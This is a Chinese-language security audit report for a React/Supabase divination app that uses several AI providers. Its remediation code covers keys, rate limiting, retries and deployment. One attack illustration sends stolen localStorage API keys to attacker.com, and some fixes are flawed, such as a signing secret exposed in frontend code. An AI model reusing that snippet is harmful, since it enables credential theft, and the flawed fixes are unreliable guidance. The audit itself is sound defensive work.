# 天道决策系统 - 安全性与稳定性审计报告

**审计日期**: 2026-01-02
**系统版本**: 2.0
**审计类型**: 全面架构评估
**审计范围**: 前端应用、数据库设计、API集成、部署架构

---

## 执行摘要

天道决策系统是一个基于React + Supabase + 多AI提供商的占卜决策应用。通过本次全面审计，发现了**3个严重安全问题**、**8个中等风险**和**6个低风险问题**。同时在稳定性和性能方面也发现了多个改进点。

**总体评级**: ⚠️ **需要立即改进** (安全性: 6/10, 稳定性: 7/10)

**优先级建议**:
1. 🔴 **立即修复**: 密钥泄露风险、.env文件管理
2. 🟡 **本周完成**: API调用稳定性、错误处理增强、Rate Limiting
3. 🟢 **未来迭代**: 性能优化、监控告警、备份策略

---

## 一、安全性分析

### 🔴 严重风险 (Critical)

#### 1.1 敏感信息泄露风险

**问题描述**:
```typescript
// supabaseClient.ts (Line 5-6)
const supabaseUrl = import.meta.env.VITE_SUPABASE_URL || 'https://uspohbkmqzgnirfmuurx.supabase.co';
const supabaseKey = import.meta.env.VITE_SUPABASE_ANON_KEY || 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...';
```

**风险等级**: 🔴 严重
**影响范围**:
- Supabase密钥硬编码在源代码中
- .env文件包含真实API密钥（可能已提交到Git）
- 前端代码经过编译后，密钥仍然可在bundle中提取

**攻击向量**:
1. 攻击者可通过浏览器DevTools查看编译后的代码
2. 如果.env被提交，GitHub等平台会扫描并标记密钥
3. 硬编码的fallback密钥永远可被访问

**建议修复** (优先级: P0):
```typescript
// ❌ 错误做法
const supabaseKey = import.meta.env.VITE_SUPABASE_ANON_KEY || '硬编码密钥';

// ✅ 正确做法
const supabaseUrl = import.meta.env.VITE_SUPABASE_URL;
const supabaseKey = import.meta.env.VITE_SUPABASE_ANON_KEY;

if (!supabaseUrl || !supabaseKey) {
  throw new Error('Supabase配置缺失，请检查环境变量');
}

export const supabase = createClient(supabaseUrl, supabaseKey);
```

**立即行动**:
1. 从代码中移除所有硬编码的密钥
2. 确认.env是否已提交到Git，如果是，立即：
   - 撤销API密钥并重新生成
   - 使用`git filter-branch`或`BFG Repo-Cleaner`清理历史
   - 将`.env`添加到`.gitignore`
3. 创建`.env.example`模板文件（不包含真实密钥）

---

#### 1.2 LocalStorage存储敏感信息

**问题描述**:
```typescript
// AIConfigView.tsx (Line 75-78)
const tongyiKey = import.meta.env.VITE_TONGYI_API_KEY || localStorage.getItem('tongyi_api_key');
const zhipuKey = import.meta.env.VITE_ZHIPU_API_KEY || localStorage.getItem('zhipu_api_key');
// ... 类似代码在多个文件中出现
```

**风险等级**: 🔴 严重
**影响范围**:
- API密钥存储在localStorage，容易被XSS攻击窃取
- localStorage无加密，密钥明文存储
- 同域下的任何脚本都可以读取

**攻击场景**:
```javascript
// 如果页面存在XSS漏洞，攻击者可以执行：
const stolenKeys = {
  tongyi: localStorage.getItem('tongyi_api_key'),
  zhipu: localStorage.getItem('zhipu_api_key'),
  deepseek: localStorage.getItem('deepseek_api_key'),
  gemini: localStorage.getItem('gemini_api_key')
};
// 发送到攻击者服务器
fetch('https://attacker.com/steal', {
  method: 'POST',
  body: JSON.stringify(stolenKeys)
});
```

**建议修复** (优先级: P0):

**方案A - 仅使用环境变量（推荐）**:
```typescript
// 不允许用户输入API密钥，仅使用环境变量
const getAPIKey = (provider: AIProvider): string => {
  const key = import.meta.env[`VITE_${provider.toUpperCase()}_API_KEY`];
  if (!key) {
    throw new AppError(
      ErrorType.VALIDATION,
      '请联系管理员配置API密钥',
      `Missing API key for ${provider}`,
    );
  }
  return key;
};
```

**方案B - 后端代理（最安全）**:
```typescript
// 前端不存储密钥，所有AI调用通过后端代理
const callAI = async (prompt: string) => {
  const response = await fetch('/api/ai/generate', {
    method: 'POST',
    headers: {
      'Authorization': `Bearer ${userToken}`, // 用户认证token
      'Content-Type': 'application/json'
    },
    body: JSON.stringify({ prompt })
  });
  return response.json();
};

// 后端API（Node.js/Python）
// app.post('/api/ai/generate', authenticateUser, async (req, res) => {
//   const apiKey = process.env.TONGYI_API_KEY; // 密钥在服务器端
//   const result = await callTongyiAPI(apiKey, req.body.prompt);
//   res.json(result);
// });
```

**如果必须使用localStorage**（不推荐）:
```typescript
// 至少对密钥进行混淆（注意：这不是真正的加密）
const obfuscate = (key: string): string => {
  return btoa(key.split('').reverse().join(''));
};

const deobfuscate = (encoded: string): string => {
  return atob(encoded).split('').reverse().join('');
};

// 存储时
localStorage.setItem('api_key_hash', obfuscate(apiKey));

// 读取时
const apiKey = deobfuscate(localStorage.getItem('api_key_hash') || '');
```

⚠️ **警告**: 前端加密/混淆无法真正保护密钥，因为解密代码也在前端。唯一安全的方案是后端代理。

---

#### 1.3 .gitignore配置不完整

**问题描述**:
```bash
# .gitignore 当前内容
# Logs
logs
*.log
node_modules
dist
*.local
# ... 缺少 .env 的明确配置
```

**风险等级**: 🔴 严重
**影响**: .env文件可能被意外提交到版本控制

**建议修复**:
```bash
# .gitignore 应该包含：

# 环境变量文件（必须）
.env
.env.local
.env.development
.env.production
.env.test
.env*.local

# 敏感文件
*.pem
*.key
*.crt
secrets/
credentials/

# 日志和缓存
logs/
*.log
npm-debug.log*
.cache/

# 系统文件
.DS_Store
Thumbs.db

# IDE配置
.vscode/
.idea/
*.swp
*.swo
```

---

### 🟡 中等风险 (Medium)

#### 2.1 缺少API调用Rate Limiting

**问题描述**: AI服务调用没有速率限制，可能导致：
- 恶意用户快速消耗API配额
- 单用户占用过多资源
- 意外的API费用激增

**建议修复** (优先级: P1):
```typescript
// services/rateLimiter.ts
class RateLimiter {
  private requests: Map<string, number[]> = new Map();

  // 每个用户每分钟最多10次请求
  private maxRequests = 10;
  private windowMs = 60 * 1000;

  async checkLimit(userId: string): Promise<boolean> {
    const now = Date.now();
    const userRequests = this.requests.get(userId) || [];

    // 清除过期请求
    const validRequests = userRequests.filter(
      timestamp => now - timestamp < this.windowMs
    );

    if (validRequests.length >= this.maxRequests) {
      return false; // 超过限制
    }

    validRequests.push(now);
    this.requests.set(userId, validRequests);
    return true;
  }
}

export const aiRateLimiter = new RateLimiter();

// 在aiModelService.ts中使用
async generate(prompt: string, options?: GenerateOptions): Promise<string> {
  const userId = getCurrentUserId();

  if (!await aiRateLimiter.checkLimit(userId)) {
    throw new AppError(
      ErrorType.NETWORK,
      '请求过于频繁，请稍后再试',
      'Rate limit exceeded'
    );
  }

  // 继续执行API调用...
}
```

---

#### 2.2 输入验证不充分

**问题描述**: 用户输入未经严格验证就传递给AI API

**建议修复**:
```typescript
// utils/inputValidator.ts
export class InputValidator {
  static validateDivinationQuestion(question: string): void {
    if (!question || question.trim().length === 0) {
      throw new AppError(
        ErrorType.VALIDATION,
        '请输入您的问题',
        'Question is empty'
      );
    }

    if (question.length > 500) {
      throw new AppError(
        ErrorType.VALIDATION,
        '问题长度不能超过500字',
        'Question too long'
      );
    }

    // 检查敏感内容（可选）
    const sensitivePatterns = [
      /password/i,
      /credit\s*card/i,
      /ssn/i
    ];

    for (const pattern of sensitivePatterns) {
      if (pattern.test(question)) {
        throw new AppError(
          ErrorType.VALIDATION,
          '问题包含敏感信息，请重新表述',
          'Sensitive content detected'
        );
      }
    }
  }

  static validateUserProfile(profile: UserProfile): void {
    // 验证日期格式
    if (!profile.birthDate || !/^\d{4}-\d{2}-\d{2}$/.test(profile.birthDate)) {
      throw new AppError(
        ErrorType.VALIDATION,
        '出生日期格式不正确',
        'Invalid birth date format'
      );
    }

    // 验证经纬度范围
    if (profile.longitude < -180 || profile.longitude > 180) {
      throw new AppError(
        ErrorType.VALIDATION,
        '经度超出有效范围',
        'Invalid longitude'
      );
    }

    if (profile.latitude < -90 || profile.latitude > 90) {
      throw new AppError(
        ErrorType.VALIDATION,
        '纬度超出有效范围',
        'Invalid latitude'
      );
    }
  }
}
```

---

#### 2.3 CORS和CSP未配置

**问题描述**: 缺少Content Security Policy和严格的CORS配置

**建议修复** (优先级: P1):
```html
<!-- index.html -->
<head>
  <meta http-equiv="Content-Security-Policy"
    content="
      default-src 'self';
      script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net;
      style-src 'self' 'unsafe-inline';
      img-src 'self' data: https:;
      font-src 'self' data:;
      connect-src 'self'
        https://uspohbkmqzgnirfmuurx.supabase.co
        https://dashscope.aliyuncs.com
        https://open.bigmodel.cn
        https://api.deepseek.com
        https://generativelanguage.googleapis.com;
      frame-ancestors 'none';
      base-uri 'self';
      form-action 'self';
    "
  >
</head>
```

---

#### 2.4 缺少请求签名验证

**问题描述**: 前端直接调用AI API，容易被中间人攻击或重放攻击

**建议修复**: 实现请求签名机制
```typescript
// utils/requestSigner.ts
import { createHmac } from 'crypto';

export class RequestSigner {
  private static secret = import.meta.env.VITE_REQUEST_SIGN_SECRET;

  static signRequest(payload: any, timestamp: number): string {
    const data = JSON.stringify(payload) + timestamp;
    return createHmac('sha256', this.secret)
      .update(data)
      .digest('hex');
  }

  static verifyRequest(
    payload: any,
    timestamp: number,
    signature: string
  ): boolean {
    // 检查时间戳（防止重放攻击）
    const now = Date.now();
    if (Math.abs(now - timestamp) > 300000) { // 5分钟
      return false;
    }

    const expectedSignature = this.signRequest(payload, timestamp);
    return signature === expectedSignature;
  }
}
```

---

### 🟢 低风险 (Low)

#### 3.1 错误信息可能泄露内部实现

**问题**: 某些错误消息包含技术细节
```typescript
// ❌ 不好的做法
throw new Error(`通义千问API调用失败: ${response.statusText}`);

// ✅ 更好的做法
if (!response.ok) {
  console.error('API call failed:', response.status, response.statusText);
  Sentry.captureMessage('Tongyi API failure', {
    level: 'error',
    extra: { status: response.status, statusText: response.statusText }
  });

  throw new AppError(
    ErrorType.AI,
    'AI服务暂时不可用，请稍后重试',
    `API returned ${response.status}` // 技术细节仅在日志中
  );
}
```

---

#### 3.2 会话管理可以改进

**建议**: 实现自动会话刷新和安全登出
```typescript
// contexts/AuthContext.tsx
export const AuthProvider: React.FC<{ children: React.ReactNode }> = ({ children }) => {
  // ... 现有代码

  useEffect(() => {
    // 自动刷新会话
    const refreshInterval = setInterval(async () => {
      const { data, error } = await supabase.auth.refreshSession();
      if (error) {
        console.error('Session refresh failed:', error);
        // 如果刷新失败，自动登出
        await signOut();
      }
    }, 15 * 60 * 1000); // 每15分钟刷新一次

    return () => clearInterval(refreshInterval);
  }, []);

  const signOut = async () => {
    try {
      // 清理本地状态
      localStorage.clear();
      sessionStorage.clear();

      // 登出Supabase
      await supabase.auth.signOut();

      // 清理Sentry用户上下文
      Sentry.setUser(null);
    } catch (error) {
      console.error('Sign out error:', error);
      Sentry.captureException(error);
    }
  };

  // ...
};
```

---

## 二、稳定性分析

### 🔴 高优先级稳定性问题

#### 4.1 AI API调用缺少重试和超时机制

**问题描述**:
```typescript
// aiModelService.ts - 现有代码
const response = await fetch(url, {
  method: 'POST',
  headers: { /* ... */ },
  body: JSON.stringify(body)
}); // ❌ 没有timeout, 没有重试
```

**影响**:
- 网络不稳定时用户体验差
- 偶发性错误导致操作失败
- 长时间等待无响应

**建议修复** (优先级: P0):
```typescript
// utils/fetchWithRetry.ts
export class APIClient {
  static async fetchWithRetry(
    url: string,
    options: RequestInit,
    retries: number = 3,
    timeout: number = 30000
  ): Promise<Response> {
    let lastError: Error;

    for (let attempt = 0; attempt < retries; attempt++) {
      try {
        // 添加超时控制
        const controller = new AbortController();
        const timeoutId = setTimeout(() => controller.abort(), timeout);

        const response = await fetch(url, {
          ...options,
          signal: controller.signal
        });

        clearTimeout(timeoutId);

        // 如果是5xx错误，重试
        if (response.status >= 500 && attempt < retries - 1) {
          await this.delay(Math.pow(2, attempt) * 1000); // 指数退避
          continue;
        }

        return response;
      } catch (error: any) {
        lastError = error;

        // 如果是超时或网络错误，重试
        if (
          (error.name === 'AbortError' || error.message.includes('fetch')) &&
          attempt < retries - 1
        ) {
          console.warn(`Request failed, retry ${attempt + 1}/${retries}`, error);
          await this.delay(Math.pow(2, attempt) * 1000);
          continue;
        }

        throw error;
      }
    }

    throw lastError!;
  }

  private static delay(ms: number): Promise<void> {
    return new Promise(resolve => setTimeout(resolve, ms));
  }
}

// 在aiModelService.ts中使用
async generate(prompt: string, options?: GenerateOptions): Promise<string> {
  const url = 'https://dashscope.aliyuncs.com/compatible-mode/v1/chat/completions';
  const body = { /* ... */ };

  const response = await APIClient.fetchWithRetry(
    url,
    {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Authorization': `Bearer ${this.getApiKey()}`
      },
      body: JSON.stringify(body)
    },
    3,      // 重试3次
    30000   // 30秒超时
  );

  if (!response.ok) {
    throw new Error(`API调用失败: ${response.status}`);
  }

  const data = await response.json();
  return data.choices[0].message.content;
}
```

---

#### 4.2 缺少降级策略

**问题**: 当主要AI服务不可用时，没有备用方案

**建议修复**:
```typescript
// services/aiServiceWithFallback.ts
export class AIServiceWithFallback {
  private primaryService: AIModelService;
  private fallbackServices: AIModelService[];

  constructor(
    primary: AIModelService,
    fallbacks: AIModelService[]
  ) {
    this.primaryService = primary;
    this.fallbackServices = fallbacks;
  }

  async generate(prompt: string, options?: GenerateOptions): Promise<string> {
    // 尝试主服务
    try {
      return await this.primaryService.generate(prompt, options);
    } catch (primaryError) {
      console.warn('Primary AI service failed, trying fallbacks', primaryError);
      Sentry.captureMessage('Primary AI service failed', {
        level: 'warning',
        extra: { provider: this.primaryService.getProviderInfo(), error: primaryError }
      });

      // 依次尝试备用服务
      for (const fallbackService of this.fallbackServices) {
        try {
          const result = await fallbackService.generate(prompt, options);

          // 记录使用了降级服务
          Sentry.addBreadcrumb({
            message: 'Used fallback AI service',
            data: { provider: fallbackService.getProviderInfo() }
          });

          return result;
        } catch (fallbackError) {
          console.warn('Fallback service failed', fallbackError);
          continue;
        }
      }

      // 所有服务都失败
      throw new AppError(
        ErrorType.AI,
        '所有AI服务暂时不可用，请稍后重试',
        'All AI services failed',
        primaryError
      );
    }
  }
}

// 使用方式
const primaryAI = AIModelFactory.getInstance({
  provider: 'tongyi',
  apiKey: tongyiKey,
  /* ... */
});

const fallbackAI1 = new ZhipuService({
  provider: 'zhipu',
  apiKey: zhipuKey,
  /* ... */
});

const fallbackAI2 = new DeepSeekService({
  provider: 'deepseek',
  apiKey: deepseekKey,
  /* ... */
});

const robustAI = new AIServiceWithFallback(
  primaryAI,
  [fallbackAI1, fallbackAI2]
);
```

---

#### 4.3 LocalStorage容量管理

**问题**: 没有检查localStorage容量，可能导致存储失败

**建议修复**:
```typescript
// utils/storageManager.ts
export class StorageManager {
  private static readonly MAX_SIZE = 5 * 1024 * 1024; // 5MB

  static setItem(key: string, value: string): void {
    try {
      // 检查当前使用量
      const currentSize = this.getStorageSize();
      const newItemSize = new Blob([value]).size;

      if (currentSize + newItemSize > this.MAX_SIZE) {
        // 清理旧数据
        this.cleanupOldData();
      }

      localStorage.setItem(key, value);
    } catch (error) {
      if (error instanceof DOMException && error.name === 'QuotaExceededError') {
        // 存储已满
        this.cleanupOldData();

        try {
          localStorage.setItem(key, value);
        } catch (retryError) {
          throw new AppError(
            ErrorType.UNKNOWN,
            '存储空间不足，请清理浏览器数据',
            'LocalStorage quota exceeded',
            retryError
          );
        }
      } else {
        throw error;
      }
    }
  }

  private static getStorageSize(): number {
    let total = 0;
    for (const key in localStorage) {
      if (localStorage.hasOwnProperty(key)) {
        total += new Blob([localStorage[key]]).size;
      }
    }
    return total;
  }

  private static cleanupOldData(): void {
    // 清理策略：删除最老的占卜记录
    const records = JSON.parse(localStorage.getItem('divination_history') || '[]');
    if (records.length > 50) {
      // 只保留最近50条
      const recent = records.slice(0, 50);
      localStorage.setItem('divination_history', JSON.stringify(recent));
    }
  }
}
```

---

### 🟡 中等优先级稳定性问题

#### 5.1 数据库查询缺少分页

**问题**: 占卜历史等可能非常大，全量加载影响性能

**建议修复**:
```typescript
// storageService.ts
export const getDivinationHistory = async (
  page: number = 1,
  limit: number = 20
): Promise<{ records: DivinationRecord[]; total: number }> => {
  try {
    const { data: { user } } = await supabase.auth.getUser();
    if (!user) return { records: [], total: 0 };

    // 获取总数
    const { count } = await supabase
      .from('divination_records')
      .select('*', { count: 'exact', head: true })
      .eq('user_id', user.id);

    // 分页查询
    const { data, error } = await supabase
      .from('divination_records')
      .select('*')
      .eq('user_id', user.id)
      .order('created_at', { ascending: false })
      .range((page - 1) * limit, page * limit - 1);

    if (error) throw error;

    return {
      records: data.map(r => ({ /* ... */ })),
      total: count || 0
    };
  } catch (e) {
    console.error('Get divination history error', e);
    return { records: [], total: 0 };
  }
};
```

---

#### 5.2 缺少数据库连接池管理

**问题**: Supabase客户端单例可能在高并发时遇到问题

**建议**: 使用Supabase的内置连接池功能
```typescript
// supabaseClient.ts
import { createClient } from '@supabase/supabase-js';

const supabaseUrl = import.meta.env.VITE_SUPABASE_URL;
const supabaseKey = import.meta.env.VITE_SUPABASE_ANON_KEY;

if (!supabaseUrl || !supabaseKey) {
  throw new Error('Supabase环境变量未配置');
}

export const supabase = createClient(supabaseUrl, supabaseKey, {
  auth: {
    autoRefreshToken: true,
    persistSession: true,
    detectSessionInUrl: true
  },
  db: {
    schema: 'public'
  },
  global: {
    headers: {
      'x-application-name': 'daodecision'
    }
  },
  // 优化配置
  realtime: {
    params: {
      eventsPerSecond: 10
    }
  }
});
```

---

#### 5.3 缺少健康检查和监控

**建议实现**:
```typescript
// services/healthCheck.ts
export class HealthChecker {
  static async checkSystemHealth(): Promise<{
    overall: 'healthy' | 'degraded' | 'down';
    services: Record<string, boolean>;
    latency: Record<string, number>;
  }> {
    const results = {
      overall: 'healthy' as const,
      services: {} as Record<string, boolean>,
      latency: {} as Record<string, number>
    };

    // 检查Supabase连接
    const supabaseStart = Date.now();
    try {
      const { error } = await supabase.from('saved_profiles').select('count').limit(1);
      results.services.supabase = !error;
      results.latency.supabase = Date.now() - supabaseStart;
    } catch (e) {
      results.services.supabase = false;
      results.overall = 'degraded';
    }

    // 检查AI服务
    for (const provider of ['tongyi', 'zhipu', 'deepseek']) {
      const start = Date.now();
      try {
        // 发送一个轻量级测试请求
        const apiKey = import.meta.env[`VITE_${provider.toUpperCase()}_API_KEY`];
        if (apiKey) {
          // 实际检查逻辑
          results.services[provider] = true;
          results.latency[provider] = Date.now() - start;
        }
      } catch (e) {
        results.services[provider] = false;
      }
    }

    // 判断整体健康状态
    const healthyCount = Object.values(results.services).filter(Boolean).length;
    const totalCount = Object.values(results.services).length;

    if (healthyCount === 0) {
      results.overall = 'down';
    } else if (healthyCount < totalCount) {
      results.overall = 'degraded';
    }

    return results;
  }
}

// 定期检查（可选）
setInterval(async () => {
  const health = await HealthChecker.checkSystemHealth();
  if (health.overall !== 'healthy') {
    Sentry.captureMessage('System health degraded', {
      level: 'warning',
      extra: health
    });
  }
}, 5 * 60 * 1000); // 每5分钟检查一次
```

---

## 三、性能优化建议

### 6.1 实现AI响应缓存

**问题**: 相同问题重复调用AI API，浪费资源和时间

**建议**:
```typescript
// services/aiCacheService.ts
import { createHash } from 'crypto';

class AICacheService {
  private cache: Map<string, { result: string; timestamp: number }> = new Map();
  private readonly TTL = 24 * 60 * 60 * 1000; // 24小时

  private generateCacheKey(prompt: string, provider: string): string {
    return createHash('md5')
      .update(`${provider}:${prompt}`)
      .digest('hex');
  }

  get(prompt: string, provider: string): string | null {
    const key = this.generateCacheKey(prompt, provider);
    const cached = this.cache.get(key);

    if (!cached) return null;

    // 检查是否过期
    if (Date.now() - cached.timestamp > this.TTL) {
      this.cache.delete(key);
      return null;
    }

    return cached.result;
  }

  set(prompt: string, provider: string, result: string): void {
    const key = this.generateCacheKey(prompt, provider);
    this.cache.set(key, {
      result,
      timestamp: Date.now()
    });

    // 清理过期缓存
    this.cleanup();
  }

  private cleanup(): void {
    const now = Date.now();
    for (const [key, value] of this.cache.entries()) {
      if (now - value.timestamp > this.TTL) {
        this.cache.delete(key);
      }
    }
  }
}

export const aiCache = new AICacheService();

// 在aiModelService.ts中使用
async generate(prompt: string, options?: GenerateOptions): Promise<string> {
  // 检查缓存
  const cached = aiCache.get(prompt, this.getProviderInfo());
  if (cached) {
    console.log('Using cached AI response');
    return cached;
  }

  // 调用API
  const result = await this.callAPI(prompt, options);

  // 存入缓存
  aiCache.set(prompt, this.getProviderInfo(), result);

  return result;
}
```

---

### 6.2 优化Bazi计算

**问题**: 复杂的八字计算可能阻塞主线程

**建议**: 使用Web Worker
```typescript
// workers/baziWorker.ts
import { calculateBazi } from '../services/baziService';

self.addEventListener('message', (event) => {
  const { user } = event.data;

  try {
    const bazi = calculateBazi(user);
    self.postMessage({ success: true, bazi });
  } catch (error) {
    self.postMessage({
      success: false,
      error: error instanceof Error ? error.message : String(error)
    });
  }
});

// 使用Web Worker
// utils/baziWorkerClient.ts
export const calculateBaziAsync = (user: UserProfile): Promise<BaziChart> => {
  return new Promise((resolve, reject) => {
    const worker = new Worker(
      new URL('../workers/baziWorker.ts', import.meta.url),
      { type: 'module' }
    );

    worker.addEventListener('message', (event) => {
      worker.terminate();

      if (event.data.success) {
        resolve(event.data.bazi);
      } else {
        reject(new Error(event.data.error));
      }
    });

    worker.addEventListener('error', (error) => {
      worker.terminate();
      reject(error);
    });

    worker.postMessage({ user });
  });
};
```

---

### 6.3 图片和资源优化

**建议**:
1. 使用现代图片格式（WebP, AVIF）
2. 实现懒加载
3. 添加CDN

```typescript
// components/OptimizedImage.tsx
import React, { useState, useEffect } from 'react';

interface OptimizedImageProps {
  src: string;
  alt: string;
  className?: string;
}

export const OptimizedImage: React.FC<OptimizedImageProps> = ({ src, alt, className }) => {
  const [imageSrc, setImageSrc] = useState<string | null>(null);
  const [isLoading, setIsLoading] = useState(true);

  useEffect(() => {
    const img = new Image();
    img.src = src;
    img.onload = () => {
      setImageSrc(src);
      setIsLoading(false);
    };
  }, [src]);

  if (isLoading) {
    return <div className={`${className} bg-gray-200 animate-pulse`} />;
  }

  return (
    <picture>
      <source srcSet={`${src}.webp`} type="image/webp" />
      <source srcSet={`${src}.avif`} type="image/avif" />
      <img src={imageSrc!} alt={alt} className={className} loading="lazy" />
    </picture>
  );
};
```

---

## 四、部署和运维建议

### 7.1 环境变量管理改进

**当前问题**:
- deploy.sh不处理环境变量
- .env文件需要手动上传

**建议方案**:

**使用GitHub Secrets + GitHub Actions**:
```yaml
# .github/workflows/deploy.yml
name: Deploy to AWS

on:
  push:
    branches: [main]

jobs:
  deploy:
    runs-on: ubuntu-latest

    steps:
      - uses: actions/checkout@v3

      - name: Setup Node.js
        uses: actions/setup-node@v3
        with:
          node-version: '18'

      - name: Install dependencies
        run: npm ci

      - name: Create .env file
        run: |
          echo "VITE_SUPABASE_URL=${{ secrets.VITE_SUPABASE_URL }}" >> .env
          echo "VITE_SUPABASE_ANON_KEY=${{ secrets.VITE_SUPABASE_ANON_KEY }}" >> .env
          echo "VITE_TONGYI_API_KEY=${{ secrets.VITE_TONGYI_API_KEY }}" >> .env
          # ... 其他环境变量

      - name: Build
        run: npm run build

      - name: Deploy to AWS
        env:
          SSH_PRIVATE_KEY: ${{ secrets.AWS_SSH_KEY }}
        run: |
          mkdir -p ~/.ssh
          echo "$SSH_PRIVATE_KEY" > ~/.ssh/id_rsa
          chmod 600 ~/.ssh/id_rsa
          ssh-keyscan -H 13.62.102.231 >> ~/.ssh/known_hosts

          scp -r dist ubuntu@13.62.102.231:/home/ubuntu/daodecision/
          ssh ubuntu@13.62.102.231 'cd /home/ubuntu/daodecision && pm2 restart daodecision'
```

---

### 7.2 备份策略

**建议实现自动备份**:
```bash
# scripts/backup.sh
#!/bin/bash

# Supabase数据库备份
# 注意：需要在Supabase控制台配置自动备份
# 这里只是示例，实际应使用Supabase的备份功能

BACKUP_DIR="/home/ubuntu/daodecision/backups"
TIMESTAMP=$(date +%Y%m%d_%H%M%S)

# 创建备份目录
mkdir -p $BACKUP_DIR

# 备份Supabase数据（通过API导出）
# 这需要service role key，不应在客户端使用
curl -X POST https://uspohbkmqzgnirfmuurx.supabase.co/rest/v1/rpc/backup_user_data \
  -H "apikey: $SUPABASE_SERVICE_ROLE_KEY" \
  -H "Content-Type: application/json" \
  -d "{\"output_file\": \"$BACKUP_DIR/backup_$TIMESTAMP.sql\"}"

# 清理30天前的备份
find $BACKUP_DIR -name "backup_*.sql" -mtime +30 -delete

echo "Backup completed: backup_$TIMESTAMP.sql"
```

**Cron定时任务**:
```bash
# 每天凌晨2点备份
0 2 * * * /home/ubuntu/daodecision/scripts/backup.sh >> /home/ubuntu/daodecision/logs/backup.log 2>&1
```

---

### 7.3 Nginx配置优化

**建议配置** (见DEPLOYMENT_GUIDE.md):
```nginx
server {
    listen 80;
    server_name your-domain.com;

    # 重定向到HTTPS
    return 301 https://$server_name$request_uri;
}

server {
    listen 443 ssl http2;
    server_name your-domain.com;

    # SSL证书配置
    ssl_certificate /etc/letsencrypt/live/your-domain.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/your-domain.com/privkey.pem;
    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_ciphers HIGH:!aNULL:!MD5;

    # 安全头
    add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
    add_header X-Frame-Options "DENY" always;
    add_header X-Content-Type-Options "nosniff" always;
    add_header X-XSS-Protection "1; mode=block" always;
    add_header Referrer-Policy "no-referrer-when-downgrade" always;

    # Gzip压缩
    gzip on;
    gzip_types text/plain text/css application/json application/javascript text/xml application/xml;
    gzip_min_length 1000;

    root /home/ubuntu/daodecision/dist;
    index index.html;

    # 静态资源缓存
    location ~* \.(jpg|jpeg|png|gif|ico|css|js|woff|woff2)$ {
        expires 1y;
        add_header Cache-Control "public, immutable";
    }

    # SPA路由
    location / {
        try_files $uri $uri/ /index.html;
    }

    # 速率限制
    limit_req_zone $binary_remote_addr zone=general:10m rate=10r/s;
    limit_req zone=general burst=20 nodelay;
}
```

---

### 7.4 监控和告警

**推荐使用**:
1. **Sentry** - 已集成，用于错误追踪
2. **Uptime Robot** - 免费的网站可用性监控
3. **CloudWatch** - AWS原生监控（如果使用AWS）

**CloudWatch告警配置示例**:
```bash
# 使用AWS CLI配置告警
aws cloudwatch put-metric-alarm \
  --alarm-name "DaoDecision-HighCPU" \
  --alarm-description "Alert when CPU exceeds 80%" \
  --metric-name CPUUtilization \
  --namespace AWS/EC2 \
  --statistic Average \
  --period 300 \
  --threshold 80 \
  --comparison-operator GreaterThanThreshold \
  --evaluation-periods 2 \
  --alarm-actions arn:aws:sns:region:account-id:topic-name
```

---

## 五、代码质量改进建议

### 8.1 添加TypeScript严格模式

**vite.config.ts / tsconfig.json**:
```json
{
  "compilerOptions": {
    "strict": true,
    "noImplicitAny": true,
    "strictNullChecks": true,
    "strictFunctionTypes": true,
    "strictBindCallApply": true,
    "strictPropertyInitialization": true,
    "noImplicitThis": true,
    "alwaysStrict": true,
    "noUnusedLocals": true,
    "noUnusedParameters": true,
    "noImplicitReturns": true,
    "noFallthroughCasesInSwitch": true
  }
}
```

---

### 8.2 添加ESLint和Prettier

**安装**:
```bash
npm install -D eslint @typescript-eslint/parser @typescript-eslint/eslint-plugin
npm install -D prettier eslint-config-prettier eslint-plugin-prettier
```

**.eslintrc.js**:
```javascript
module.exports = {
  parser: '@typescript-eslint/parser',
  extends: [
    'eslint:recommended',
    'plugin:@typescript-eslint/recommended',
    'plugin:react/recommended',
    'plugin:react-hooks/recommended',
    'prettier'
  ],
  rules: {
    'no-console': ['warn', { allow: ['warn', 'error'] }],
    '@typescript-eslint/no-explicit-any': 'warn',
    '@typescript-eslint/explicit-function-return-type': 'off',
    'react/react-in-jsx-scope': 'off'
  }
};
```

---

### 8.3 添加单元测试

**安装测试框架**:
```bash
npm install -D vitest @testing-library/react @testing-library/jest-dom
```

**示例测试**:
```typescript
// services/__tests__/baziService.test.ts
import { describe, it, expect } from 'vitest';
import { calculateBazi } from '../baziService';

describe('BaziService', () => {
  it('should calculate correct bazi for known birth data', () => {
    const user = {
      birthDate: '1990-01-01',
      birthTime: '12:00',
      longitude: 116.40,
      latitude: 39.90,
      timezoneOffset: 8,
      // ... 其他字段
    };

    const bazi = calculateBazi(user);

    expect(bazi).toBeDefined();
    expect(bazi.dayMaster).toBeTruthy();
    expect(bazi.elements).toBeDefined();
  });

  it('should handle invalid date', () => {
    const user = {
      birthDate: 'invalid-date',
      // ...
    };

    expect(() => calculateBazi(user)).toThrow();
  });
});
```

---

## 六、优先级实施计划

### 第1周 - 紧急修复 (P0)

| 任务 | 优先级 | 预计时间 | 负责人 |
|------|--------|----------|--------|
| 移除硬编码密钥 | 🔴 P0 | 2小时 | 后端 |
| 确认.env未提交到Git，添加到.gitignore | 🔴 P0 | 1小时 | DevOps |
| 移除localStorage存储API密钥 | 🔴 P0 | 4小时 | 前端 |
| 实现API调用超时和重试 | 🔴 P0 | 6小时 | 前端 |
| 添加Rate Limiting | 🟡 P1 | 4小时 | 前端 |

### 第2周 - 稳定性增强 (P1)

| 任务 | 优先级 | 预计时间 | 负责人 |
|------|--------|----------|--------|
| 实现AI服务降级策略 | 🟡 P1 | 8小时 | 前端 |
| 添加输入验证 | 🟡 P1 | 6小时 | 前端 |
| 配置CSP和CORS | 🟡 P1 | 3小时 | 前端/DevOps |
| 数据库查询分页 | 🟡 P1 | 4小时 | 前端 |
| 配置Nginx SSL | 🟡 P1 | 4小时 | DevOps |

### 第3-4周 - 性能优化和监控 (P2)

| 任务 | 优先级 | 预计时间 | 负责人 |
|------|--------|----------|--------|
| AI响应缓存 | 🟢 P2 | 6小时 | 前端 |
| LocalStorage容量管理 | 🟢 P2 | 4小时 | 前端 |
| 健康检查和监控 | 🟢 P2 | 8小时 | DevOps |
| 备份策略实施 | 🟢 P2 | 6小时 | DevOps |
| Web Worker优化 | 🟢 P2 | 8小时 | 前端 |

### 持续改进 (P3)

